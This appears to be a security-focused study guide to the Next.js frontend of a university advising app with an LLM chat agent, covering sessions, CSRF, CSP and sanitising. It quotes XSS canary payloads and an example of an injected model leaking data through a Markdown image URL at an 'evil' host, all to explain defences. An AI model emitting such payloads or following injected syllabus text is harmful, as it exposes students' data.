# The frontend

## How this part works

The frontend is one Next.js application. Next.js is a React framework that can also run
server code. We use it for two jobs at once:

1. It serves the web pages (home, login, chat, advisor, admin).
2. It is a small server that sits between the browser and the Python backend.

Job 2 is called a **BFF** ("backend for frontend"). This is decision 10 and DV-01.

```
 BROWSER (TB-1)             NEXT.JS SERVER = BFF (TB-2)           FASTAPI
+------------------+      +------------------------------+     +-------------+
| pages/*.tsx      |      | middleware.ts  (CSP nonce)   |     | /v1/auth/.. |
| lib/client.ts    | ---> | pages/api/session.ts         | --> | /v1/chat    |
|   api("chat")    |      | pages/api/[...path].ts       |     | /v1/uploads |
| lib/sanitize.ts  |      |   lib/server/routes.ts       |     | /v1/advisor |
|                  | <--- |   lib/server/session.ts      | <-- | /v1/admin   |
| holds: cookie    |      |   lib/server/backend.ts      |     +-------------+
|        CSRF token|      | holds: JWT, role, CSRF token |      not published
+------------------+      +------------------------------+      to the host
     only talks to                 |  BACKEND_MODE=mock
     its own origin                +--> lib/server/mock.ts
```

In `docker-compose.yml` only the frontend publishes a port (`127.0.0.1:3000`). The backend
has no published port, so a browser cannot call it directly.

### The BFF, from scratch

The backend identifies a caller by a **JWT** (JSON Web Token: a signed text that says "this
is user X with role Y until time Z"). Anyone holding the JWT can act as that user. If the
browser held it, any malicious script on our page could read it and send it away.

So the browser never gets it. At login the BFF receives the JWT, keeps it in its own memory,
and gives the browser only a random session id. On each request the BFF looks the id up,
finds the JWT, and adds it to the request it sends to the backend.

### Cookies

A **cookie** is a small value the server asks the browser to store and send back on every
later request to the same site. Ours is `ug_sid`. Its flags matter:

| Flag | Meaning | Attack it limits |
|---|---|---|
| `HttpOnly` | page scripts cannot read it | stealing the session by XSS |
| `SameSite=Strict` | not sent on requests from other sites | CSRF |
| `Max-Age=1800` | dies after 30 minutes | long reuse of a stolen cookie |
| `Secure` | sent over HTTPS only (production) | sniffing on the network |

The value is `<random id>.<HMAC>`. An **HMAC** is a fingerprint of a text made with a secret
key. Without the key you cannot produce a valid one, so a made-up cookie is rejected before
the server even looks it up.

### CSRF

**CSRF** (cross-site request forgery): you are signed in to UniGuide, then you visit an evil
page. That page makes your browser send `POST /api/advisor/petitions/2/decision`. The
browser attaches your cookies by itself, so the server might think you meant it.

We have three defences:

1. `SameSite=Strict`: the browser does not attach the cookie on cross-site requests.
2. The `Origin` header (set by the browser, not by page code) must match our host.
3. A **CSRF token**: a second random secret that the page must put in the header
   `x-csrf-token`. The evil site cannot read it, because browsers stop one site from reading
   another site's responses.

### CSP and the nonce

**XSS** (cross-site scripting) means an attacker gets their own script to run inside our
page. **CSP** (Content Security Policy) is an HTTP response header that tells the browser
what it is allowed to load and run. Even if hostile HTML slips in, the browser refuses it.

A **nonce** is a random value used once. For every page request the server invents a new
nonce, puts it in the CSP header, and puts the same value on its own `<script>` tags. The
browser runs a script only if its nonce matches. An attacker who injects a script cannot
guess the nonce, so the script does not run.

```
middleware.ts  nonce = random
   |  response header: Content-Security-Policy: script-src 'nonce-abc' ...
   |  request  header: x-nonce: abc
   v
_document.tsx  reads x-nonce, writes <script nonce="abc">
   v
browser        runs only scripts that carry nonce="abc"
```

### Sanitising

The chat reply is written by a language model. The model can be tricked by a hostile
syllabus or petition (T-01, T-03). So its text is **untrusted**: treat it like input from a
stranger.

React escapes text by default: `{value}` shows `<img>` as the five visible characters, not
as an image. That is safe, and most of our pages do exactly that. But the model writes
**Markdown** (bold, lists, tables), and to show formatting we must turn it into HTML.
**Sanitising** means cleaning that HTML so only harmless parts survive. We use `marked`
(Markdown to HTML) then `DOMPurify` (remove everything not on an allow-list). There is
exactly one such path: `lib/sanitize.ts`.

So there are two independent walls against T-03: the sanitiser, and the CSP behind it.

### One request, end to end

The student types "Drop MATH-2301-02".

1. `pages/chat.tsx` calls `api("POST", "chat", csrf, {message})`.
2. `lib/client.ts` sends `fetch("/api/chat")` with the cookie and `x-csrf-token`.
3. `middleware.ts` adds security headers.
4. `pages/api/[...path].ts` checks: route allowed, session, role, CSRF, body shape.
5. `lib/server/backend.ts` calls `POST /v1/chat` with `Authorization: Bearer <JWT>`.
6. The backend verifies the JWT again and runs the agent. It answers with
   `reply_markdown`, `tool_events` and `pending_confirm`.
7. The page renders the reply through `SafeMarkdown`, shows one chip per tool event, and
   shows a Confirm card.
8. Pressing Confirm sends `POST /api/chat/confirm` with the `confirm_id`.

### What the frontend does not do

It enforces no university rule. Prerequisites, seats, two-admin approval, ownership of
records: all of that is in the backend and the database. Hiding a button is only comfort.
If an examiner asks "what if someone edits the JavaScript?", the answer is: nothing is
gained, because the BFF and the backend check again.

## Server side: sessions and the proxy

### `frontend/lib/server/session.ts`

**Owner:** Salma El Marakby · **Controls/threats:** C-01 (T-03), C-04 (T-02), DV-01 ·
**Size:** 119 lines

**What it is for** - It is the BFF's session store: it creates, reads and destroys sessions,
and performs the CSRF check. The JWT lives only here. Without this file the browser would
have to hold the JWT, and POSTs would have no CSRF protection.

**Connections**
- Called by: `pages/api/session.ts`, `pages/api/[...path].ts`.
- Calls: Node's `crypto` (`createHmac`, `randomBytes`, `timingSafeEqual`).
- Reads/writes: an in-memory `Map`; the env vars `SESSION_SECRET`, `NODE_ENV`,
  `COOKIE_INSECURE`.

**Walkthrough**

- `Role`, `Session` (lines 10-19): a session holds `id`, `jwt`, `role`, `user` (display
  name), `csrf` and `expiresAt` in milliseconds.
- `COOKIE`, `SESSION_TTL_MS` (lines 21-22): cookie name `ug_sid`; lifetime 30 minutes, the
  same as the JWT lifetime in `backend/app/security/sso.py`.
- `store` (lines 25-26): the `Map` is hung on `globalThis` so that every API route bundle
  (and dev hot reload) sees the same sessions. Without this, login could write to one copy
  of the map and the proxy could read another.
- `secret()` (lines 28-35): returns `SESSION_SECRET` as bytes. It throws if the value is
  missing, is `change-me`, or is shorter than 32 characters. This is **fail closed**: a
  badly configured server makes no sessions instead of weak ones.
- `sign(id)` (lines 37-39): HMAC-SHA256 of the id, as base64url text.
- `safeEqual(a, b)` (lines 41-45): constant-time comparison.

```ts
return x.length === y.length && timingSafeEqual(x, y);
```

  A normal `===` can stop at the first different character, so response time may leak how
  much of a guess was right. `timingSafeEqual` always takes the same time. It throws on
  different lengths, hence the length test first.
- `readCookie(req)` (lines 47-55): splits the `Cookie` header on `;` and returns the value
  of `ug_sid`. `v.join("=")` keeps any `=` inside the value.
- `setCookie(res, value, maxAgeSec)` (lines 57-60):

```ts
const secure = process.env.NODE_ENV === "production"
  && process.env.COOKIE_INSECURE !== "1" ? "; Secure" : "";
// Path=/; HttpOnly; SameSite=Strict; Max-Age=...
```

  (The excerpt is re-wrapped.) `Secure` is added in production unless someone opts out.
- `sweep(now)` (lines 62-64): deletes every expired session. It runs only when a new session
  is created, so no timer is needed.
- `createSession(res, jwt, role, user)` (lines 66-80): sweeps, builds a session with a
  32-byte random id and a separate 32-byte random CSRF token, stores it, and sets the cookie
  to `id.sign(id)`.
- `getSession(req)` (lines 82-94): the gate for every request.

```ts
const [id, mac] = raw.split(".");
if (!id || !mac || !safeEqual(mac, sign(id))) return undefined;
const session = store.get(id);
```

  No cookie, bad shape, bad HMAC, unknown id or expired: all give `undefined`. An expired
  entry is deleted on sight.
- `destroySession(req, res)` (lines 96-100): removes the server entry and sends an empty
  cookie with `Max-Age=0`. Deleting on the server is what really ends the session: a copy of
  the old cookie is now useless.
- `sameOrigin(req)` (lines 102-112): true only if there is an `Origin` header and its host
  equals the `Host` header. A missing or unparsable Origin means false.
- `csrfOk(req, session)` (lines 114-119): same origin **and** the `x-csrf-token` header
  equals the session's token (constant-time).

**Security notes**
- Random 256-bit id: cannot be guessed (T-02).
- HMAC on the id: random junk cookies are rejected without touching the store.
- Remove `HttpOnly` and any XSS can read the session id.
- Remove `csrfOk` and only `SameSite` is left between an evil page and a petition decision.

**Weak points**
- Sessions live in process memory. A restart signs everyone out and the BFF cannot run as
  two replicas (stated in the file header and `docs/system_card.md`).
- `sameOrigin` compares host and port only, not `http` versus `https`.
- There is no cap on the number of live sessions.
- `docker-compose.yml` serves plain HTTP with `NODE_ENV=production` (set in the
  Dockerfile), so the cookie is marked `Secure`. Chrome and Firefox accept that on
  localhost; another browser or another host name might not (inferred).

**Check yourself**
- *Why both an HMAC and a server-side store?* The HMAC rejects forged values cheaply. The
  store holds the data and lets us revoke a session.
- *Can the cookie be turned into a JWT?* No. It is only a random id. The JWT never leaves
  the server.

### `frontend/pages/api/session.ts`

**Owner:** Salma El Marakby · **Controls/threats:** C-01, C-04 (T-02) · **Size:** 41 lines

**What it is for** - The one endpoint for signing in, asking "who am I", and signing out.
A file under `pages/api/` becomes a server route, so this is `/api/session`.

**Connections**
- Called by: `lib/client.ts` (`useSession`), `pages/login.tsx`, `pages/index.tsx`,
  `components/Layout.tsx` (logout), `scripts/screenshots.mjs`.
- Calls: `devLogin` in `lib/server/backend.ts`; functions of `lib/server/session.ts`.

**Walkthrough**
- `USERNAME_RE` (line 9): `^[a-z0-9_-]{1,32}$`.
- `handler` (lines 11-41): first sets `Cache-Control: no-store`, so no proxy or browser
  cache keeps a response containing the CSRF token.
  - **GET** (14-18): 401 `E_AUTH` without a session, else `{user, role, csrf}`. Note what is
    missing: the JWT.
  - **POST** (20-30): login.

```ts
if (!sameOrigin(req)) return res.status(403).json({ code: "E_AUTH" });
// ... check the username shape ...
const login = await devLogin(username);
if (!login) return res.status(401).json({ code: "E_AUTH" });
destroySession(req, res);
const s = createSession(res, login.jwt, login.role, login.user);
```

    There is no session yet, so there is no CSRF token; the Origin check stands in for it.
    `destroySession` before `createSession` gives a fresh id at every login. That stops
    **session fixation** (an attacker planting a known id before you sign in).
  - **DELETE** (32-37): if there is a session, CSRF is required; then destroy; 204.
  - Anything else (39-40): 405 with an `Allow` header.

**Security notes** - Without the Origin check on POST, an evil page could sign your browser
in as the attacker's account ("login CSRF"). `role` and `user` come from the backend's
reply, never from the request body.

**Weak points**
- Login takes only a username. This is the dev SSO stand-in (DV-10). Anyone who can reach
  port 3000 can sign in as `admin1`. The backend refuses dev login when
  `UNIGUIDE_ENV=prod`.
- The BFF accepts `_` and `-` in usernames; the backend's pattern
  (`backend/app/api/auth.py` line 72) does not. Such a name is simply reported as 401.
- No rate limit on login attempts in the BFF.

**Check yourself**
- *Why does logout need CSRF?* Otherwise another site could sign you out at will.
- *What does the browser learn after login?* Its display name, role and CSRF token.

### `frontend/pages/api/[...path].ts`

**Owner:** Salma El Marakby · **Controls/threats:** C-04 (T-02), C-11, C-01, C-15 ·
**Size:** 40 lines

**What it is for** - The proxy. `[...path]` is Next.js syntax for "catch every path under
`/api/` that has no more specific file". It is the only door from the browser to the
backend's data routes.

**Connections**
- Called by: every `api(...)` call from the pages.
- Calls: `matchRoute` (`routes.ts`), `getSession`, `csrfOk` (`session.ts`), `callBackend`
  (`backend.ts`) or `mockCall` (`mock.ts`).

**Walkthrough**
- `config` (line 9): the request body may be at most 3 MB. The largest legal body is a 2 MB
  PDF, which is about 2.8 MB once base64-encoded (base64 turns bytes into plain text).
- `CODE_RE` (line 11): the shape of a legal error code.
- `handler` (lines 13-40), checks in a fixed order:

```ts
const hit = matchRoute(req.method ?? "", path);
if (!hit) return res.status(404).json({ code: "E_NOT_FOUND" });
const session = getSession(req);
if (!session) return res.status(401).json({ code: "E_AUTH" });
if (!hit.route.roles.includes(session.role)) return res.status(403)...
if (hit.route.method === "POST") {
  if (!csrfOk(req, session)) ...        // 403
  if (hit.route.validate && !hit.route.validate(req.body)) ...  // 400
}
```

  1. Is this method and path on the list? If not, 404.
  2. Is there a session? If not, 401.
  3. Does the role fit? If not, 403.
  4. For POST: CSRF, then body shape.
  - Lines 28-32: build the backend path from the route (not from the raw URL) and call the
    backend with the session's JWT, or the mock.
  - Lines 34-39: for status 500 and above, only a fixed code passes through. Other replies
    are passed as they are, because the backend already answers errors as `{"code": ...}`
    (`backend/app/api/errors.py`).

**Security notes**
- The allow-list means the browser cannot reach `/v1/auth/dev-login`, `/docs` or any future
  backend route by guessing.
- The backend URL is built from a regex match of digits and fixed words, so a path trick
  such as `../` cannot redirect the call.
- Removing step 3 would not open the data, because the backend checks the role again. That
  is **defence in depth**: two checks, one of them the control of record.

**Weak points**
- 4xx bodies are passed through unfiltered. Safe only while the backend keeps returning
  fixed codes there.
- No rate limiting here. Chat is limited by the backend; uploads are not.

**Check yourself**
- *Why check CSRF only on POST?* GET routes change nothing. The backend states there is no
  GET that changes anything (`backend/app/api/portal.py`).
- *What does the browser get if the backend crashes?* A status code and a fixed `E_` code,
  never a stack trace.

### `frontend/lib/server/routes.ts`

**Owner:** Salma El Marakby · **Controls/threats:** C-04 (T-02), C-01 (T-03), C-15 (T-21),
R10 · **Size:** 59 lines

**What it is for** - The table of everything the browser may ask the backend to do, and who
may ask. If it is not in this table, it does not exist for the browser.

**Connections**
- Called by: `pages/api/[...path].ts`.
- Backend targets: routes in `backend/app/api/chat.py`, `uploads.py`, `portal.py`.

**Walkthrough**
- `Route` (lines 6-12): `method`, `pattern` (regex on the path after `/api/`), `roles`,
  `backend` (builds the backend path), optional `validate`.
- `ID`, `MAX_MESSAGE`, `MAX_NOTE`, `MAX_UPLOAD_B64` (lines 14-17): numeric ids of up to 10
  digits; chat 2000 characters; note 1000; base64 length of a 2 MB file (C-16).
- `isObj`, `str` (lines 19-20): "is a plain object" and "is a non-empty string up to max".
- `ROUTES` (lines 22-50):

| Method and path | Role | Body check |
|---|---|---|
| POST `chat` | student | `message` 1..2000 |
| POST `chat/confirm` | student | `confirm_id`, `decision` |
| GET `uploads` | student | - |
| POST `uploads` | student | `filename`, `content_b64` |
| GET `petitions` | student | - |
| GET `advisor/petitions` | advisor | - |
| POST `advisor/petitions/{id}/decision` | advisor | approved/rejected, note |
| GET, POST `admin/catalog/requests` | admin | `catalog` is an object |
| POST `.../requests/{id}/approve` or `reject` | admin | an object |
| GET, POST `admin/kill-switch` | admin | `on` is boolean |
| GET `admin/audit` | admin | - |

  The decision route (lines 35-38) is the only way a petition is decided, and it allows only
  the role `advisor` (R10, invariant 2).
- `matchRoute(method, path)` (lines 52-59): first route whose method and regex match, else
  `null`. All patterns are anchored with `^` and `$`, so `chatXYZ` does not match `chat`.

**Security notes** - Students cannot even send an approval request through the BFF. Length
limits stop huge bodies early. The real validation is the Pydantic models in the backend,
which also forbid extra fields.

**Weak points** - The `validate` functions ignore extra properties; the backend rejects
them. This is not a hole, only a weaker first filter.

**Check yourself**
- *How would you add a new backend feature to the UI?* Add the backend route, then one line
  here with method, pattern, roles and validator.
- *A student calls `/api/admin/audit`. What happens?* 403 `E_DENIED` from the proxy.

### `frontend/lib/server/backend.ts`

**Owner:** Salma El Marakby · **Controls/threats:** decision 10, C-11, C-04 ·
**Size:** 79 lines

**What it is for** - The only code that talks to FastAPI. It also chooses between the real
backend and the mock.

**Connections**
- Called by: `pages/api/[...path].ts`, `pages/api/session.ts`.
- Calls: `fetch` to `BACKEND_URL`; `mockLogin` in `mock.ts`.
- Reads: `BACKEND_MODE`, `UNIGUIDE_ENV`, `BACKEND_URL`.

**Walkthrough**
- `BackendMode`, `backendMode()` (lines 7-16): default is `live`. Only the exact value
  `mock` selects the mock, and that throws when `UNIGUIDE_ENV=prod`.
- `backendUrl()` (lines 18-22): requires `BACKEND_URL`, removes a trailing slash.
- `BackendReply` (lines 24-27): `{status, body}`.
- `callBackend(method, path, jwt, body)` (lines 30-58):

```ts
const headers = { accept: "application/json" };
if (jwt) headers.authorization = `Bearer ${jwt}`;
// ...
redirect: "error",
signal: AbortSignal.timeout(270_000),
```

  (Types omitted.) Headers are built from nothing: no browser header or cookie is copied.
  `redirect: "error"` means a redirect cannot send our JWT somewhere else. The 270 second
  timeout is longer than the backend's 240 second worker timeout, because the local model is
  slow on CPU. A non-JSON reply becomes `{code: "E_UPSTREAM"}`; a network failure or
  timeout becomes 502 with the same code.
- `LoginResult`, `ROLES` (lines 60-66).
- `devLogin(username)` (lines 69-79): in mock mode, ask the mock. Otherwise
  `POST /v1/auth/dev-login` without a JWT, then check the reply: status 200, string token,
  string user, and a role from the known list. Anything else returns `null`.

**Security notes** - Not forwarding browser headers stops a caller from injecting their own
`Authorization` header. Checking the role stops an unexpected value from entering a session.

**Weak points** - The link to the backend is plain HTTP inside the Docker network
`net_edge` (`BACKEND_URL: http://backend:8000`).

**Check yourself**
- *Can a user send their own JWT?* No. The BFF writes the `Authorization` header itself.
- *Why refuse mock in prod?* The mock has fake users and none of the real controls.

### `frontend/lib/server/mock.ts`

**Owner:** Salma El Marakby · **Controls/threats:** none (stand-in only) ·
**Size:** 220 lines

**What it is for** - A fake backend, so the UI could be built before the real one existed
and can still be shown without a database or model. It imitates response shapes and error
codes. **It implements no real control.** Never present a mock-mode result as security
evidence.

**Connections**
- Called by: `backend.ts` (`mockLogin`), `pages/api/[...path].ts` (`mockCall`); both load it
  only when `backendMode() === "mock"`.
- Reads/writes: in-memory state on `globalThis.__ugMock`. Types from `lib/api-types.ts`.

**Walkthrough**
- `USERS`, `mockLogin` (lines 11-22): five fake accounts; the "JWT" is the text
  `mock.<username>`.
- `Section`, `MockPetition`, `initState` (lines 27-55): three sections (one full),
  enrolments, pending confirms, uploads, two seeded petitions (one with a syllabus
  comparison), catalog requests, kill switch, audit list, id counters.
- Lines 56-57: store the state once on `globalThis`.
- `now`, `log` (lines 59-67): `log` adds a row at the front of the audit list, keeps 200,
  and gives a **random** string as `hash`. There is no hash chain here.
- `ok`, `err` (lines 69-70): reply builders.
- `SECTION_RE`, `chat(user, message)` (lines 74-124): not a model, just keyword rules,
  tested in this order:
  - "approve" or "override": `E_UNKNOWN_TOOL` event and a refusal.
  - "register" plus a section id: checks kill switch, existence, already enrolled, seats;
    on success updates state and logs a fake notification.
  - "drop" plus a section id: creates a `confirm_id`, returns `pending_confirm`.
  - "petition": a Markdown table, marked `tainted`.
  - "record", "transcript", "enrolled": lists enrolments.
  - Otherwise: a canned catalog answer that **echoes the message** inside a quote. That
    lets you test the sanitiser with harmless canary strings (VT-03).
- `confirm(user, id, decision)` (lines 126-145): deletes the id first (single use), checks
  the owner, handles cancel, kill switch, and the drop.
- `mockCall(method, path, jwt, body)` (lines 149-220): a router made of `if` statements.
  Uploads only look at the `%PDF` magic bytes and return fixed extraction values. Advisor
  decisions only work on open petitions. Catalog decisions refuse the requester
  (line 203). Unknown paths give 404.

**Security notes** - The guard is `backendMode()`: opt-in only and refused in prod.

**Weak points** (each one is a way the mock differs from the live backend and can hide a
bug in the UI)
- `requested_by` is the display name (line 193); live sends the admin id. This hides the
  bug in `pages/admin/index.tsx`.
- Audit rows put an allow/deny word in `verdict` and `OK`/`E_` in `code`; live puts the
  phase in `verdict` and the database verdict in `code`. This hides the audit page bug.
- A failed confirm gives 409 `E_CONFIRM_REQUIRED`; live gives 200 with an `E_NOT_FOUND`
  tool event (`backend/app/harness/loop.py` lines 134-136).
- The docker image contains this file; setting `BACKEND_MODE=mock` with the default
  `UNIGUIDE_ENV=dev` switches the running stack to fake answers.

**Check yourself**
- *Why is a working demo in mock mode not proof of C-07?* The mock only copies the
  behaviour. The real binding of a Confirm to a call is in the backend.

### `frontend/pages/api/healthz.ts`

**Owner:** Salma El Marakby · **Controls/threats:** none · **Size:** 5 lines

**What it is for** - Answers `200 {"status": "ok"}` to say the Next.js process is alive.

**Connections** - Called by: nothing in the repository (`docker-compose.yml` has no
healthcheck for the frontend). Calls: nothing.

**Walkthrough** - `handler` (lines 3-5): ignores the request and returns the fixed body. It
needs no session and leaks no version or configuration.

**Weak points** - It does not check that the backend is reachable.

## Browser protection: headers, nonce and sanitiser

### `frontend/middleware.ts`

**Owner:** Kareem Rashed (file header) · **Controls/threats:** C-01 (T-03) ·
**Size:** 34 lines

**What it is for** - **Middleware** is code Next.js runs before a request is handled. Ours
creates the nonce and sets the security headers. Without it there is no CSP, and the
sanitiser would be the only wall against injected script.

**Connections**
- Called by: Next.js, for every path except `_next/static`, `_next/image`, `favicon.ico`.
- Sets the `x-nonce` request header read by `pages/_document.tsx`.
- Tested by: `tests/verification/test_vt_data.py` (VT-03).

**Walkthrough**
- Line 7: `const nonce = btoa(crypto.randomUUID());` a new random value per request,
  base64-encoded.
- Line 8: `dev` is true only under `next dev`.
- Lines 9-20, the policy. Learn each line:

```ts
"default-src 'self'",
`script-src 'self' 'nonce-${nonce}' 'strict-dynamic'${dev ? " 'unsafe-eval'" : ""}`,
`style-src 'self' 'nonce-${nonce}'`,
"img-src 'self'",
"font-src 'self'",
"connect-src 'self'",
"object-src 'none'",
"base-uri 'none'",
"form-action 'self'",
"frame-ancestors 'none'",
```

| Directive | What it stops |
|---|---|
| `default-src 'self'` | loading anything else from other sites |
| `script-src` + nonce | injected inline or foreign scripts |
| `style-src` | injected styles, including `style="..."` attributes |
| `img-src 'self'` | leaking data through a remote image URL |
| `font-src 'self'` | remote fonts |
| `connect-src 'self'` | `fetch` to an attacker's server |
| `object-src 'none'` | plugins |
| `base-uri 'none'` | a `<base>` tag redirecting relative URLs |
| `form-action 'self'` | forms posting to another site |
| `frame-ancestors 'none'` | **clickjacking** (our page hidden in their frame) |

  `'strict-dynamic'` means a script that has the nonce may load further scripts; browsers
  that support it then ignore the host list. Next.js needs this to load its page chunks.
  `'unsafe-eval'` is added only in development, for hot reload.

  The `img-src` line matters for LLMs: a tricked model could write
  `![x](https://evil/?data=...)`, and merely displaying it would send data out.
- Lines 22-24: copy the request headers, add `x-nonce`, pass them on.
- Lines 25-28: set the CSP, plus `X-Content-Type-Options: nosniff` (do not guess file
  types), `Referrer-Policy: no-referrer`, and `Permissions-Policy` (no camera, microphone,
  location).
- `config.matcher` (lines 32-34): a regex that excludes static build files.

**Security notes** - Delete the middleware and XSS protection depends on one library. Add
`'unsafe-inline'` to `script-src` and the nonce stops mattering in older browsers; VT-03
checks it is absent.

**Weak points**
- Excluded static files get none of these headers (including `nosniff`).
- No `Strict-Transport-Security` header; this deployment has no TLS.

**Check yourself**
- *Why must the nonce change every request?* A fixed nonce could be read once and reused.
- *Why are there no `style={{...}}` props in the pages?* The CSP blocks style attributes
  without permission. That is why the meter uses classes `w0` to `w100`.

### `frontend/pages/_document.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** C-01 (T-03) · **Size:** 32 lines

**What it is for** - `_document` is Next.js's template for the HTML shell, rendered on the
server only. It puts the nonce on the scripts. Without it the CSP would block Next's own
scripts and the app would be dead.

**Connections** - Reads the `x-nonce` header from `middleware.ts`. Cooperates with
`components/ThemeToggle.tsx` through `localStorage` key `ug-theme`.

**Walkthrough**
- `Props` (line 6): the normal document props plus `nonce`.
- `THEME_BOOT` (lines 8-9): a one-line script. It reads the saved theme and sets
  `data-theme` on `<html>` before the page is painted, so there is no white flash. It only
  accepts `light` or `dark`, and swallows errors if storage is blocked.
- `getInitialProps` (lines 12-16): takes the nonce from the request header.
- `render` (lines 18-31): `<Head nonce={nonce}>`, the theme script, `<Main />` (the page),
  `<NextScript nonce={nonce} />` (Next's scripts).

```tsx
{nonce && <script nonce={nonce}
  dangerouslySetInnerHTML={{ __html: THEME_BOOT }} />}
```

  `dangerouslySetInnerHTML` is React's way to insert raw text. Here the text is a constant
  we wrote, with no user data in it, so it is safe. No nonce means no script at all.

**Security notes** - This is the one inline script in the app and it is nonce-protected.

**Check yourself**
- *Is `dangerouslySetInnerHTML` used with untrusted data here?* No. It is used in two
  places: this constant, and the output of DOMPurify in `SafeMarkdown.tsx`.

### `frontend/pages/_app.tsx`

**Owner:** Salma El Marakby · **Controls/threats:** C-01 · **Size:** 10 lines

**What it is for** - `_app` wraps every page. It loads the global stylesheet and forces
every page to be rendered per request.

**Connections** - Imports `styles/globals.css`. Used by Next.js for all pages.

**Walkthrough**
- `UniGuideApp` (lines 6-8): renders the current page with its props.
- Line 10:

```tsx
UniGuideApp.getInitialProps = async (ctx: AppContext) => App.getInitialProps(ctx);
```

  It looks like it does nothing. Its effect: Next.js can no longer pre-build pages at build
  time. A pre-built page would carry no fresh nonce, and the CSP would block its scripts.

**Check yourself**
- *What breaks if line 10 is removed?* Pages with no server data get built once, their
  script tags have no matching nonce, and the browser refuses to run them.

### `frontend/lib/sanitize.ts`

**Owner:** Kareem Rashed · **Controls/threats:** C-01 (T-03), invariant 11 ·
**Size:** 23 lines

**What it is for** - The only function that turns untrusted Markdown into HTML. Without it
we would either show raw `**stars**` or inject model output into the page.

**Connections**
- Called by: `components/SafeMarkdown.tsx` only.
- Calls: `marked.parse`, `DOMPurify.sanitize`.
- Tested by: VT-03 in `tests/verification/test_vt_data.py`.

**Walkthrough**
- `ALLOWED_TAGS` (line 8): paragraphs, breaks, bold, italic, lists, code, quotes, `h3`,
  `h4`, and table tags. **Not** `a`, `img`, `script`, `style`, `iframe`, `form`, `svg`.
- `renderUntrustedMarkdown(markdown)` (lines 10-23):

```ts
if (typeof window === "undefined") {
  throw new Error("renderUntrustedMarkdown must run in the browser");
}
const html = marked.parse(markdown, { async: false, gfm: true }) as string;
return DOMPurify.sanitize(html, {
  ALLOWED_TAGS,
  ALLOWED_ATTR: [],
  ALLOW_DATA_ATTR: false,
  ALLOW_ARIA_ATTR: false,
  KEEP_CONTENT: true,
  RETURN_TRUSTED_TYPE: false,
});
```

  Step by step: refuse to run on the server (DOMPurify needs a browser DOM, and without one
  it could not clean anything); convert Markdown to HTML (`gfm` enables tables); clean it.
  - `ALLOWED_ATTR: []` is the key line. With no attributes there is no `href`, `src`,
    `onerror`, `style` or `class`.
  - `ALLOW_DATA_ATTR` and `ALLOW_ARIA_ATTR` close two extra categories that DOMPurify would
    otherwise let through.
  - `KEEP_CONTENT: true` keeps the text of a removed tag: a link becomes its words.
  - `RETURN_TRUSTED_TYPE: false` returns a plain string.

**Security notes** - Example: the canary `<img src=x onerror=alert(1)>` loses the whole
`img`. `[x](javascript:alert(1))` becomes the letter `x`. Order matters: sanitise **after**
Markdown conversion, because the conversion itself creates HTML.

**Weak points**
- VT-03 does not run this function. It reads the file as text and checks that
  `ALLOWED_ATTR: []` is present and `img` is not in the list. No JavaScript test feeds a
  canary through the sanitiser; the repository has no frontend tests at all. CI only type
  checks, builds and audits (`.github/workflows/ci.yml`, job `frontend`).
- It removes links but not text that looks like a URL. A model can still write an address
  for the student to copy.

**Check yourself**
- *Why not just allow safe links?* A link is a way to send data out or to phish. The
  assistant does not need links, so we remove the whole risk.
- *Sanitise before or after `marked`?* After.

### `frontend/components/SafeMarkdown.tsx`

**Owner:** Kareem Rashed · **Controls/threats:** C-01 (T-03) · **Size:** 14 lines

**What it is for** - A React component that displays untrusted Markdown safely.

**Connections** - Called by: `pages/chat.tsx`. Calls: `renderUntrustedMarkdown`.

**Walkthrough**
- `SafeMarkdown({text})` (lines 6-14): state `html` starts as `null`. An **effect** (code
  React runs in the browser after rendering) calls the sanitiser and stores the result.
  Until then the raw text is shown as an ordinary escaped React child. Afterwards the clean
  HTML is inserted.

```tsx
if (html === null) return <div className="md">{text}</div>;
return <div className="md" dangerouslySetInnerHTML={{ __html: html }} />;
```

**Security notes** - Both states are safe. The server render never touches raw HTML,
because effects do not run on the server.

**Check yourself**
- *Where would you look if someone added a second `dangerouslySetInnerHTML`?* Search the
  frontend for it. Only this file and `_document.tsx` should have it.

## Shared client code

### `frontend/lib/client.ts`

**Owner:** Salma El Marakby · **Controls/threats:** C-01 (`connect-src`), CSRF ·
**Size:** 79 lines

**What it is for** - The browser's helpers: one function to call the BFF, one hook to
require a session, one hook to load lists. A **hook** is a React function (name starting
with `use`) that gives a component state or effects.

**Connections**
- Called by: all pages and `components/Layout.tsx`.
- Calls: `/api/<path>` on the same origin.

**Walkthrough**
- `ApiResult<T>` (lines 8-13): `{ok, status, data, code}`.
- `api(method, path, csrf?, body?)` (lines 15-41): adds `x-csrf-token` when given, sends
  JSON, with `credentials: "same-origin"` (send our cookie) and `cache: "no-store"`. It
  **never throws**: a network error returns `status: 0, code: "E_UPSTREAM"`. `data` is set
  only on success; `code` is read from the body if it is a string.
- `useSession(roles?)` (lines 44-65): on first mount it calls `GET /api/session`. No
  session: go to `/login`. Wrong role: go to that role's home. Otherwise return the session.
  The `live` flag stops a state update if the component was closed meanwhile.
- `homeFor(role)` (lines 67-69): `/chat`, `/advisor` or `/admin`.
- `useLoader(load, enabled)` (lines 72-79): runs `load` when `enabled` becomes true and
  gives a `reload` function. Pages wrap `load` in `useCallback` so it keeps the same
  identity; otherwise the effect would loop for ever. Despite its comment ("polling"), it
  does not poll.

**Security notes** - The redirect in `useSession` is convenience, not protection. The BFF
and backend check every call.

**Weak points** - The session is checked only when a page mounts. If it expires while you
stay on the page, calls show "Please sign in again." but nothing redirects.

**Check yourself**
- *Where is the CSRF token kept in the browser?* Only in React state. It is fetched again
  on each page, never put in `localStorage`.

### `frontend/lib/api-types.ts`

**Owner:** Salma El Marakby with Mikhael Khalil (contract 8) ·
**Controls/threats:** C-01, C-07, C-11 · **Size:** 136 lines

**What it is for** - TypeScript descriptions of what the BFF returns, plus the user-facing
error messages. The header comment is a rule: fields marked "untrusted" are shown as plain
text or through the sanitiser, never as raw HTML.

**Connections** - Imported by pages, components, `client.ts` and `mock.ts`. Mirrors the
backend responses in `portal.py`, `uploads.py` and `harness/loop.py`.

**Walkthrough**
- `Role`, `SessionInfo` (lines 5-11).
- `ToolEvent` (13-16): tool name and `OK` or an `E_` code.
- `PendingConfirm` (18-22): `confirm_id`, tool `drop_section`, `section_id` (C-07).
- `ChatReply` (24-29): `reply_markdown` (untrusted), `tool_events`, `pending_confirm`,
  `tainted`. **Taint** means this turn read untrusted free text, so risky actions are
  locked.
- `Extraction`, `UploadItem` (31-44): the four fields from the isolated parser, and an
  upload with status `pending`, `parsed` or `failed`.
